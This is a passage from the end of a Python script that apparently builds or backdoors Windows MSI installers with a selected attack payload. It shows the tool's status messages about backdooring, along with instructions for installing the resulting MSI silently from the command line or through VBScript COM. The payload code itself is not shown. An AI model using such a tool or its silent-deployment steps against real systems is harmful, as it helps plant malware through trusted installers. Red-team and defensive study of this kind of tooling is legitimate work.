            w = "backdoor"

        Logger.text(f"\n[-] Could not {w} MSI {args.attack} installer!")

    else:
        if args.outfile.lower().endswith(".msi"):
            Logger.text(f'''-------------------------------------------------------------------------

[1] To {Logger.colorize("INSTALL", "cyan")} your MSI use one of the following methods:

    (1) Simply double-click on it

    (2) Install quietly from command line:
        cmd> {Logger.colorize(f"{args.outfile} /q", "green")}

    (3) Install through COM (here's VBScript):

        With CreateObject("WindowsInstaller.Installer")
            .UILevel = 2
            .InstallProduct("{args.outfile}")
        End With


[2] To {Logger.colorize("UNINSTALL", "cyan")} your MSI, follow:

    (1) Uninstall quietly from command line:
        cmd> {Logger.colorize(f"msiexec /q /x {args.outfile}", "green")}

    (2) Uninstall through COM (here's VBScript):

        With CreateObject("WindowsInstaller.Installer")
            .UILevel = 2
            .InstallProduct "{args.outfile}", "REMOVE=ALL"
        End With

-------------------------------------------------------------------------''')

        w = "Created a new MSI"
        if len(args.infile) > 0:
            w = "Input MSI backdoored"

        Logger.text(f"\n[+] {w} with {args.attack} attack.")


@atexit.register
def goodbye():
    try:
        colorama.deinit()
    except Exception:  # noqa: BLE001, S110
        pass


if __name__ == "__main__":
    main()
